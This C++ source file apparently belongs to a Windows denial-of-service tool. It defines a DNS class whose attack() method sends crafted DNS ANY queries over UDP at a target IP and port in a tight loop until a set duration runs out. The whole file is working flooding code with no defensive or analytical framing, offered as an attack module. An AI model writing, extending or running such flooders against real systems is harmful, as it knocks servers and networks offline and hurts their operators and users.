#include "DNS.h"
#include <iostream>
#include <chrono>
#include <winsock2.h>
#include <ws2tcpip.h>

#pragma comment(lib, "ws2_32.lib")

DNS::DNS(const std::string& target, int port, int duration) : target(target), port(port), duration(duration) {
}

void DNS::attack() {
    char query[512] = "\x45\x67\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01\x02\x73\x6c\x00\x00\xff\x00\x01\x00\x00\x29\xff\xff\x00\x00\x00\x00\x00\x00";
    auto start_time = std::chrono::steady_clock::now();
    while (true) {
        auto current_time = std::chrono::steady_clock::now();
        auto elapsed_time = std::chrono::duration_cast<std::chrono::seconds>(current_time - start_time).count();
        if (elapsed_time >= duration) {
            break;
        }

        SOCKET sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);  // Using UDP instead of TCP
        if (sock == INVALID_SOCKET) {
            std::cerr << "Socket creation failed: " << WSAGetLastError() << std::endl;
            continue;
        }
        
        struct sockaddr_in server;
        server.sin_family = AF_INET;
        inet_pton(AF_INET, target.c_str(), &server.sin_addr);
        server.sin_port = htons(port);

        int sendResult = sendto(sock, query, sizeof(query), 0, (struct sockaddr*)&server, sizeof(server));
        if (sendResult == SOCKET_ERROR) {
            std::cerr << "Failed to send packet: " << WSAGetLastError() << std::endl;
        }
        /*else {
            std::cout << "Sent " << sendResult << " bytes via UDP" << std::endl;
        }*/

        closesocket(sock);
    }
}
